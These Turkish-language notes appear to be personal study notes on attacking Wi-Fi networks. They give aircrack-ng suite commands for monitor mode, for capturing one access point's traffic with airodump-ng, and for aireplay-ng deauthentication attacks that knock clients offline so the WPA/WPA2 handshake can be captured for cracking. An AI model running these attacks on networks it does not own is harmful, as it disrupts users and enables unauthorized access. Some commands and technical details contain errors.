┌──(maxwell㉿Maxwell)-[~]
└─$ iwconfig
lo        no wireless extensions.

eth0      no wireless extensions.


2 Adet modu bulunmaktadir;

-Monitor
-Managed

Monitor:Bagli olmadigimiz aglar hakkinda bilgi toplayabiliriz. 
Managed:Internete baglanabiliriz.

Ornek olarak:

airmon -ng start wlan0


Belli bir aga ozel bilgi edinmek:


-airpdump -ng -channel<channel> -bssid <bssid> -write <file_name> <interface>

-airodump -ng --channel12 --bssid 40:30:20:10 --write test mon0



Deauthentication attack:(Yetkisizlendirme)

Ornegin bazi clientlari ve modeme bagli cihazlarini agdan atmak icin kullanilirlar.

-aireplay -ng -deauth <#packets> -a <AP> <interface>
ex: aireplay-ng --deauth 1000 -a 10:20:30:40 mon0

-aireplay-ng --deauth <#packets> -a <AP> -c <target> <interface>
ex: aireplay -ng --deauth 1000 -a 10:20:30:40 -c 00:AA:11:BB mon 0



![deauthentication-packet](https://user-images.githubusercontent.com/47897362/197404838-04dfb8ad-9d57-4be6-8639-74dd3d2a90c7.png)
Örnek bir deauthentication paketi

Bu saldırıyı yapmamızdaki asıl amaç ağa bağlı olan kullanıcının bağlantısını kopartarak modemle tekrar iletişim haline geçerken yollayacağı handshake paketini yakalamaktır. WPA/WPA2 ile şifrelenmiş bir kablosuz ağın şifresini kırabilmek için de access pointin 4’lü el sıkışma (TCP 4 Way Handshake) dediğimiz paketleri yakalamamız gerekmektedir.

Handshake paketleri istemcinin, access pointe bağlanırken dörtlü el sıkışma olduğu sırada oluşturulduğundan, herhangi bir istemcinin access pointe bağlanması gerekmektedir. Handshake yakalamanın yolu da herhangi bir kullanıcının ağa bağlanmasını beklemek, yada bağlı olan kullanıcıyı deauthentication saldırısı ile ağdan koparıp tekrar ağa bağlanırken, dörtlü el sıkışmanın gerçekleştiği sırada handshake paketlerini yakalayıp kaydetmektir.





